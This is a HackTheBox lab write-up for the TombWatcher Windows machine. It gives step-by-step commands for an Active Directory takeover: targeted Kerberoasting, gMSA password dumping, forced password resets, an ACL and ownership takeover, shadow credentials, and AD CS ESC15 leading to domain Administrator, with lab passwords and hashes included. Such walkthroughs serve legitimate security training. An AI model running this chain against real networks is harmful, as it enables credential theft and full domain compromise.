---
description: >-
  TombWatcher HackTheBox Medium Windows writeup covering Active Directory
  enumeration, ACL abuse, targeted Kerberoasting, gMSA password recovery, shadow
  credentials, and AD CS ESC15.
icon: microsoft
---

# TombWatcher HackTheBox Writeup: AD ACL Abuse and AD CS ESC15

{% embed url="https://app.hackthebox.com/machines/tombwatcher" %}

{% hint style="warning" %}
**Skills:**

* Active Directory enumeration with SMB and BloodHound
* Targeted Kerberoasting and gMSA password recovery
* ACL abuse with ownership changes and shadow credentials
* Active Directory Recycle Bin recovery and AD CS ESC15
{% endhint %}

As is common in real life Windows pentests, you will start the TombWatcher box with credentials for the following account: henry / H3nry\_987TGV!

### Reconnaissance

Create a workspace and confirm that the target is reachable:

```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.232.167
```

<figure><img src="../../.gitbook/assets/image (3052).png" alt=""><figcaption></figcaption></figure>

Run a full TCP port scan:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.129.232.167 -oG allPorts
```

The scan identifies the following open ports:

> 53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49666,49695,49696,49698,49716,49732,54914

<figure><img src="../../.gitbook/assets/image (3053).png" alt=""><figcaption></figcaption></figure>

Enumerate service versions:

```bash
nmap -sCV -p53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49666,49695,49696,49698,49716,49732,54914 10.129.232.167 -oN targeted
```

<figure><img src="../../.gitbook/assets/image (3081).png" alt=""><figcaption></figcaption></figure>

Add the domain controller and domain names to `/etc/hosts`:

```bash
echo '10.129.232.167 dc01.tombwatcher.htb tombwatcher.htb' >> /etc/hosts
```

<figure><img src="../../.gitbook/assets/image (3054).png" alt=""><figcaption></figcaption></figure>

### Active Directory enumeration

Enumerate domain users with the supplied credentials:

```bash
nxc smb 10.129.232.167 -u 'henry' -p 'H3nry_987TGV!' --users | awk {'print $5'}
```

> Administrator\
> Guest\
> krbtgt\
> Henry\
> Alfred\
> sam\
> john

<figure><img src="../../.gitbook/assets/image (3082).png" alt=""><figcaption></figcaption></figure>

Collect Active Directory data with BloodHound:

```bash
bloodhound-python -u 'henry' -p 'H3nry_987TGV!' -d tombwatcher.htb -dc DC01.tombwatcher.htb -ns 10.129.232.167 -c All --zip
```

BloodHound shows that `henry` has `WriteSPN` over `alfred`.

<figure><img src="../../.gitbook/assets/image (3083).png" alt=""><figcaption></figcaption></figure>

Use the permission to perform targeted Kerberoasting. Synchronize time first to avoid Kerberos clock-skew issues:

```bash
faketime "$(rdate -n 10.129.232.167 -p | awk '{print $2, $3, $4}' | date -f - "+%Y-%m-%d %H:%M:%S")" zsh

targetedKerberoast.py -v -d 'tombwatcher.htb' -u 'henry' -p 'H3nry_987TGV!'
```

This returns an NTLM hash for `alfred`.

<figure><img src="../../.gitbook/assets/image (3084).png" alt=""><figcaption></figcaption></figure>

Crack the hash:

```bash
john --wordlist=`fzf-wordlists` hash 
```

The password is `basketball`.

<figure><img src="../../.gitbook/assets/image (3085).png" alt=""><figcaption></figcaption></figure>

### Group membership and gMSA recovery

`alfred` has an outbound `AddSelf` permission over the `INFRASTRUCTURE` group.

<figure><img src="../../.gitbook/assets/image (3086).png" alt=""><figcaption></figcaption></figure>

Add `alfred` to the group:

```bash
bloodyAD --host "10.129.232.167" -d "tombwatcher.htb" -u "Alfred" -p "basketball" add groupMember "INFRASTRUCTURE" "Alfred"
```

Verify the membership:

```bash
net rpc group members "INFRASTRUCTURE" -U "tombwatcher.htb"/"alfred"%"basketball" -S "10.129.232.167"
```

<figure><img src="../../.gitbook/assets/image (3087).png" alt=""><figcaption></figcaption></figure>

Members of this group can read the gMSA password for `ansible_dev`. This provides the account's NTLM hash.

<figure><img src="../../.gitbook/assets/image (3088).png" alt=""><figcaption></figcaption></figure>

Dump the gMSA password:

```bash
gMSADumper.py -u 'alfred' -p 'basketball' -d 'tombwatcher.htb'
```

This returns the NTLM hash.

<figure><img src="../../.gitbook/assets/image (3089).png" alt=""><figcaption></figcaption></figure>

Validate the hash:

```bash
nxc smb 10.129.232.167 -u 'ansible_dev$' -H 49ac0e043f08822a1d5ac558277e1cfb
```

<figure><img src="../../.gitbook/assets/image (3090).png" alt=""><figcaption></figcaption></figure>

`ansible_dev$` has permission to force a password change for `sam`.

<figure><img src="../../.gitbook/assets/image (3091).png" alt=""><figcaption></figcaption></figure>

Set a new password:

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.167 -u 'ansible_dev$' -H 49ac0e043f08822a1d5ac558277e1cfb -M change-password -o USER="Sam" NEWPASS='Password1234!'
```
{% endcode %}

Verify the new credentials:

{% code overflow="wrap" %}
```bash
nxc smb 10.129.232.167 -u 'Sam' -p 'Password1234!'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3092).png" alt=""><figcaption></figcaption></figure>

### Shadow credentials and initial access

`sam` has `WriteOwner` permission over `john`.

<figure><img src="../../.gitbook/assets/image (3093).png" alt=""><figcaption></figcaption></figure>

Change the owner to `sam`:

{% code overflow="wrap" %}
```bash
bloodyAD --host '10.129.232.167' -d 'tombwatcher.htb' -u 'sam' -p 'Password1234!' set owner 'john' 'sam' 
```
{% endcode %}

Grant `sam` full control over `john`:

{% code overflow="wrap" %}
```bash
dacledit.py -action write -rights FullControl -principal sam -target john tombwatcher.htb/sam:Password1234!
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3095).png" alt=""><figcaption></figcaption></figure>

Add shadow credentials to `john` and recover the NTLM hash:

```bash
certipy shadow auto -u 'sam@tombwatcher.htb' -p 'Password1234!' -account 'john' -dc-ip '10.129.232.167' -target dc01.tombwatcher.htb -ns 10.129.232.167
```

<figure><img src="../../.gitbook/assets/image (3094).png" alt=""><figcaption></figcaption></figure>

The `john` NTLM hash is `ad9324754583e3e42b55aad4d3b8d2bf`. The command also generates `john.ccache`.

Connect with the hash:

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.232.167 -u 'John' -H ad9324754583e3e42b55aad4d3b8d2bf
```
{% endcode %}

Connect as `john` and retrieve the user flag:

<figure><img src="../../.gitbook/assets/image (3096).png" alt=""><figcaption></figcaption></figure>

### AD CS ESC15 privilege escalation

Check for vulnerable certificate templates:

{% code overflow="wrap" %}
```bash
certipy find \
  -u 'John@TOMBWATCHER.HTB' \
  -hashes 'ad9324754583e3e42b55aad4d3b8d2bf' \
  -target-ip "10.129.232.167" \
  -dc-ip "10.129.232.167" \
  -stdout -vulnerable
```
{% endcode %}

No vulnerable certificate templates are reported.

<figure><img src="../../.gitbook/assets/image (3103).png" alt=""><figcaption></figcaption></figure>

However, `john` has `GenericAll` over AD CS.

<figure><img src="../../.gitbook/assets/image (3105).png" alt=""><figcaption></figcaption></figure>

List deleted Active Directory objects:

{% code overflow="wrap" %}
```bash
Get-ADObject -IncludeDeletedObjects -Filter {IsDeleted -eq $true}
```
{% endcode %}

This identifies the deleted `cert_admin` account.

<figure><img src="../../.gitbook/assets/image (3112).png" alt=""><figcaption></figcaption></figure>

Restore the account:

{% code overflow="wrap" %}
```bash
Get-ADObject -Filter 'sAMAccountName -eq "cert_admin"' -IncludeDeletedObjects | Sort-Object -Property whenDeleted -Descending | Select-Object -First 1 | Restore-ADObject
```
{% endcode %}

Verify that the account exists:

{% code overflow="wrap" %}
```bash
Get-ADUser cert_admin
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3114).png" alt=""><figcaption></figcaption></figure>

Enable the account and reset its password:

{% code overflow="wrap" %}
```bash
Enable-ADAccount -Identity cert_admin

Set-ADAccountPassword -Identity cert_admin -Reset -NewPassword (ConvertTo-SecureString "CertPass" -AsPlainText -Force)
```
{% endcode %}

Enumerate certificate vulnerabilities as `cert_admin`:

{% code overflow="wrap" %}
```bash
nxc ldap 10.129.232.167 -u 'cert_admin' -p 'CertPass'  -M certipy-find
```
{% endcode %}

The account can exploit ESC15.

<figure><img src="../../.gitbook/assets/image (3118).png" alt=""><figcaption></figcaption></figure>

Request a certificate for `Administrator`:

{% code overflow="wrap" %}
```bash
certipy req -u cert_admin -p 'CertPass' -dc-ip 10.129.232.167 -ca tombwatcher-CA-1 -template 'WebServer' -upn Administrator -sid 'S-1-5-21-1392491010-1358638721-2126982587-500' -application-policies 'Client Authentication'
```
{% endcode %}

The request saves `administrator.pfx`.

<figure><img src="../../.gitbook/assets/image (3124).png" alt=""><figcaption></figcaption></figure>

Authenticate through LDAPS with the certificate:

{% code overflow="wrap" %}
```bash
certipy auth -pfx administrator.pfx -dc-ip 10.129.232.167 -ldap-shell
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3138).png" alt=""><figcaption></figcaption></figure>

Reset the `Administrator` password:

{% code overflow="wrap" %}
```bash
change_password Administrator 'Password1234!'
```
{% endcode %}

Connect as `Administrator` and retrieve the root flag:

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.232.167 -u 'Administrator' -p 'Password1234!'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3139).png" alt=""><figcaption></figcaption></figure>
